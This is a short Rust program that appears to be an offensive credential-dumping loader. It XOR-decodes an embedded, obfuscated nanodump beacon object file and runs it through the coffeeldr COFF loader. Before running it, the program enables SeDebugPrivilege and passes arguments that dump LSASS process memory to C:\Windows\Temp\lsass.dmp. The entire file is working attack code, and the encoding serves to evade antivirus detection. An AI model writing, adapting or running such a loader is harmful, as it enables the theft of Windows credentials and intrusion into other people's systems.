use coffeeldr::CoffeeLdr;
use windows_sys::Win32::Foundation::{GetLastError, ERROR_SUCCESS};
use std::ffi::CString;

fn enable_debug_privilege() -> bool {
    unsafe {
        let mut h_token = std::ptr::null_mut();
        let h_process = windows_sys::Win32::System::Threading::GetCurrentProcess();

        if windows_sys::Win32::System::Threading::OpenProcessToken(
            h_process,
            windows_sys::Win32::Security::TOKEN_ADJUST_PRIVILEGES | windows_sys::Win32::Security::TOKEN_QUERY,
            &mut h_token,
        ) == 0
        {
            println!("OpenProcessToken failed, error: {}", GetLastError());
            return false;
        }

        let mut luid = std::mem::zeroed();
        let name = b"SeDebugPrivilege\0"; // IMPORTANTE: usar literal
        if windows_sys::Win32::Security::LookupPrivilegeValueA(
            std::ptr::null(),
            name.as_ptr(),
            &mut luid,
        ) == 0
        {
            println!("LookupPrivilegeValueA failed, error: {}", GetLastError());
            return false;
        }

        let mut tp: windows_sys::Win32::Security::TOKEN_PRIVILEGES = std::mem::zeroed();
        tp.PrivilegeCount = 1;
        tp.Privileges[0].Luid = luid;
        tp.Privileges[0].Attributes = windows_sys::Win32::Security::SE_PRIVILEGE_ENABLED;

        let res = windows_sys::Win32::Security::AdjustTokenPrivileges(
            h_token,
            0,
            &mut tp,
            0,
            std::ptr::null_mut(),
            std::ptr::null_mut(),
        );

        if res == 0 {
            println!("AdjustTokenPrivileges failed, error: {}", GetLastError());
            return false;
        }

        // Verificar que se ajustó correctamente
        if GetLastError() == ERROR_SUCCESS {
            println!("SeDebugPrivilege enabled successfully.");
            true
        } else {
            println!("AdjustTokenPrivileges returned success but privilege not fully enabled, error: {}", GetLastError());
            false
        }
    }
}

fn is_admin() -> bool {
    use windows_sys::Win32::UI::Shell::IsUserAnAdmin;
    unsafe { IsUserAnAdmin() != 0 }
}

const XOR_KEY: u8 = 0xAA;

fn main() {
    let encoded = include_bytes!("/home/kraken/temp/nano_rust/bofs/nanodump.x64.o.enc");

    let mut decoded = Vec::with_capacity(encoded.len());
    for &b in encoded.iter() {
        decoded.push(b ^ XOR_KEY);
    }

    println!("Is admin: {}", is_admin());
    enable_debug_privilege();

    let args_str = format!("-sk C:\\Windows\\Temp\\lsass.dmp");
    let args_cstring = CString::new(args_str).unwrap();
    let mut arg_bytes = args_cstring.into_bytes_with_nul();
    let arg_ptr = arg_bytes.as_mut_ptr();

    let mut coffee = CoffeeLdr::new(&*decoded).unwrap();
    let output = coffee.run("go", Some(arg_ptr), None).unwrap();
    println!("{output}");
    println!("Done!");
}

